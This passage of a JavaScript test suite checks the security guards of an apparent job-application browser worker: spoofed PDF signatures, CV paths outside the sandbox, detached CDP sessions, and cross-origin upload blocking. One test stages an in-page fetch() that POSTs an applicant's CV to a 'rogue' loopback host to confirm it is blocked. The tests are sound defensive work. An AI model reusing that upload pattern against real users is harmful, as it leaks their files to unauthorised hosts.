      html: '<!doctype html><html><body><form action="https://acme.wd5.myworkdayjobs.com/careers/job/1/apply" method="post"><input type="text" data-automation-id="legalNameSection_firstName"><input type="file" data-automation-id="file-upload-input-file" accept=".pdf"><button type="button" data-automation-id="bottom-navigation-next-button">Next</button></form></body></html>',
      buildPlan: (_root, cvPath) => ({
        planId: 'p94-wd-sig',
        planType: 'WORKDAY',
        version: 1,
        targetUrl: 'https://acme.wd5.myworkdayjobs.com/careers/job/1/apply',
        correlation: { applicationId: 'app-1', jobId: 'job-1' },
        package: { cv: { path: cvPath, versionId: 'v1', sha256: spoofSha, jobId: 'job-1', applicationId: 'app-1' } },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://acme.wd5.myworkdayjobs.com/careers/job/1/apply' } },
          { id: 'apply', type: StepType.WORKDAY_APPLY, policy: Policy.AUTO, params: { identity: {} } },
        ],
      }),
    },
    {
      name: 'ZOHO_RECRUIT',
      url: 'https://acme.zohorecruit.com/jobs/1',
      html: '<!doctype html><html><body><div class="field"><div class="lyteLabel">First Name *</div><input type="text"></div><div class="field"><div class="lyteLabel">Resume *</div><input type="file" accept=".pdf"></div></body></html>',
      buildPlan: (_root, cvPath) => ({
        planId: 'p94-zoho-sig',
        planType: 'ZOHO_RECRUIT',
        version: 1,
        targetUrl: 'https://acme.zohorecruit.com/jobs/1',
        correlation: { applicationId: 'app-1', jobId: 'job-1' },
        package: { cv: { path: cvPath, versionId: 'v1', sha256: spoofSha, jobId: 'job-1', applicationId: 'app-1' } },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://acme.zohorecruit.com/jobs/1' } },
          { id: 'apply', type: StepType.ZOHO_RECRUIT_APPLY, policy: Policy.AUTO, params: { identity: {} } },
        ],
      }),
    },
    {
      name: 'LEVER',
      url: 'https://jobs.lever.co/acme/1/apply',
      html: '<!doctype html><html><body><input type="file" name="resume"></body></html>',
      buildPlan: (_root, cvPath) => ({
        planId: 'p94-lever-sig',
        planType: 'LEVER',
        version: 1,
        targetUrl: 'https://jobs.lever.co/acme/1/apply',
        correlation: { applicationId: 'app-1', jobId: 'job-1' },
        fields: [{ key: 'resume', label: 'Resume', htmlType: 'file', required: false, selector: '[name="resume"]', classification: 'SUPPORTED_AUTO', value: '', valueSource: 'cv', reason: 'cv', options: [] }],
        package: { cv: { path: cvPath, versionId: 'v1', sha256: spoofSha, jobId: 'job-1', applicationId: 'app-1' } },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://jobs.lever.co/acme/1/apply' } },
          { id: 'apply', type: StepType.LEVER_APPLY, policy: Policy.AUTO, params: { fields: [{ key: 'resume', htmlType: 'file', selector: '[name="resume"]', classification: 'SUPPORTED_AUTO', value: '' }] } },
        ],
      }),
    },
  ];

  for (const s of scenarios) {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), `p94-sig-${s.name}-`));
    const cvPath = path.join(root, 'cv.pdf');
    fs.writeFileSync(cvPath, spoofPdf);
    const worker = new BrowserWorker({
      statePath: path.join(root, 'state.json'),
      artifactDir: root,
      onPageCreated: async (page) => {
        await page.route(`${s.url}**`, (route) => route.fulfill({ contentType: 'text/html', body: s.html }));
      },
    });
    try {
      await assert.rejects(
        () => worker.execute(s.buildPlan(root, cvPath)),
        (err) => err instanceof HardStopError && /ARTIFACT_SIGNATURE_MISMATCH/.test(err.reason),
        `${s.name} must refuse spoofed .pdf before setInputFiles`,
      );

      // Sandbox path containment & SHA-256 verification remain preserved alongside signature checks
      const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-outside-'));
      try {
        const outsidePath = path.join(outsideDir, 'outside.pdf');
        const goodBytes = validPdf(`${s.name}-outside`);
        const goodSha = sha(goodBytes);
        fs.writeFileSync(outsidePath, goodBytes);
        const outsidePlan = s.buildPlan(root, outsidePath);
        if (outsidePlan.package.artifacts?.[0]) {
          outsidePlan.package.artifacts[0].sha256 = goodSha;
        }
        outsidePlan.package.cv.sha256 = goodSha;
        const uploadStep = outsidePlan.steps.find((st) => st.type === StepType.UPLOAD_FILE);
        if (uploadStep) uploadStep.params.sha256 = goodSha;
        await assert.rejects(
          () => worker.execute(outsidePlan),
          (err) => err instanceof HardStopError && err.reason === 'ARTIFACT_PATH_OUTSIDE_SANDBOX_DIR',
          `${s.name} must still reject artifact paths outside the worker sandbox`,
        );
      } finally {
        fs.rmSync(outsideDir, { recursive: true, force: true });
      }
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  }
});

test('Phase 9.4 detached CDP sentinel fails closed on BrowserWorker dedicated ATS before setInputFiles', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-detach-'));
  const cvPath = path.join(root, 'cv.pdf');
  const cvBytes = validPdf('detach-cv');
  fs.writeFileSync(cvPath, cvBytes);

  let detachTrigger = null;
  const fakeChromium = {
    async launch(opts) {
      const realBrowser = await chromium.launch(opts);
      const origNewCdp = realBrowser.newBrowserCDPSession.bind(realBrowser);
      let hubSession = null;
      realBrowser.newBrowserCDPSession = async () => {
        hubSession = await origNewCdp();
        detachTrigger = async () => { if (hubSession) await hubSession.detach(); };
        return hubSession;
      };
      return realBrowser;
    },
  };

  const worker = new BrowserWorker({
    chromium: fakeChromium,
    statePath: path.join(root, 'state.json'),
    artifactDir: root,
    onPageCreated: async (page) => {
      await page.route('https://jobs.lever.co/**', (route) => route.fulfill({
        contentType: 'text/html',
        body: '<!doctype html><html><body><input type="file" name="resume"></body></html>',
      }));
      const origGoto = page.goto.bind(page);
      page.goto = async (...args) => {
        const res = await origGoto(...args);
        if (detachTrigger) await detachTrigger();
        return res;
      };
    },
  });

  try {
    await assert.rejects(
      () => worker.execute({
        planId: 'p94-detach-lever',
        planType: 'LEVER',
        version: 1,
        targetUrl: 'https://jobs.lever.co/acme/1/apply',
        correlation: { applicationId: 'app-1', jobId: 'job-1' },
        fields: [{ key: 'resume', label: 'Resume', htmlType: 'file', required: false, selector: '[name="resume"]', classification: 'SUPPORTED_AUTO', value: '', valueSource: 'cv', reason: 'cv', options: [] }],
        package: { cv: { path: cvPath, versionId: 'v1', sha256: sha(cvBytes), jobId: 'job-1', applicationId: 'app-1' } },
        steps: [
          { id: 'nav', type: StepType.NAVIGATE, policy: Policy.AUTO, params: { url: 'https://jobs.lever.co/acme/1/apply' } },
          { id: 'apply', type: StepType.LEVER_APPLY, policy: Policy.AUTO, params: { fields: [{ key: 'resume', htmlType: 'file', selector: '[name="resume"]', classification: 'SUPPORTED_AUTO', value: '' }] } },
        ],
      }),
      (err) => err instanceof HardStopError && err.reason === 'UPLOAD_REDIRECT_GUARD_UNAVAILABLE',
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Phase 9.4 Ashby and Greenhouse permit documented sibling upload origins and reject unrecognized hosts', async () => {
  // Real multi-origin check over HTTP loopback testing uploadRequestDecision + sentinel with Greenhouse sibling pair
  const boards = await origin('gh-boards', async (req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<!doctype html><html><body><input id="cv" type="file"></body></html>');
  });
  const jobBoards = await origin('gh-job-boards', async (_req, res) => {
    res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
    res.end('{"ok":true}');
  });
  const rogue = await origin('gh-rogue', async (_req, res) => {
    res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
    res.end('{"ok":true}');
  });

  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'p94-gh-pair-'));
  const cvPath = path.join(dir, 'cv.pdf');
  const cvBytes = validPdf('gh-pair');
  fs.writeFileSync(cvPath, cvBytes);

  const opened = await openHardenedBrowser({
    chromiumImpl: chromium,
    headless: true,
    egressPolicy: { allowLocalTestHosts: true, localTestPorts: [boards.port, jobBoards.port, rogue.port] },
  });

  try {
    const sentinel = installUploadRedirectSentinel(opened.context, `${boards.origin}/acme/jobs/1`, {
      mode: SentinelMode.NO_BODY_FORWARDING,
      allowedOrigins: [boards.origin, jobBoards.origin],
      blockCrossOriginUploads: true,
    });
    const page = await opened.context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${boards.origin}/acme/jobs/1`);
    await page.setInputFiles('#cv', cvPath);

    const outcome = await page.evaluate(async ({ okTarget, badTarget }) => {
      const f = document.getElementById('cv').files[0];
      const fd1 = new FormData(); fd1.append('cv', f);
      const okResp = await fetch(`${okTarget}/applications`, { method: 'POST', body: fd1 });
      const fd2 = new FormData(); fd2.append('cv', f);
      let badSent = false;
      try { await fetch(`${badTarget}/applications`, { method: 'POST', body: fd2 }); badSent = true; } catch { badSent = false; }
      return { okStatus: okResp.status, badSent };
    }, { okTarget: jobBoards.origin, badTarget: rogue.origin });

    assert.equal(outcome.okStatus, 200);
    assert.equal(outcome.badSent, false);
    const uploaded = await filesOf(jobBoards.hits[0]);
    assert.equal(sha(uploaded[0].bytes), sha(cvBytes));
    assert.equal(rogue.hits.length, 0);
  } finally {
    await opened.context.close().catch(() => {});
    await opened.browser.close().catch(() => {});
    await opened.egress.close();
    await Promise.all([boards.close(), jobBoards.close(), rogue.close()]);
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
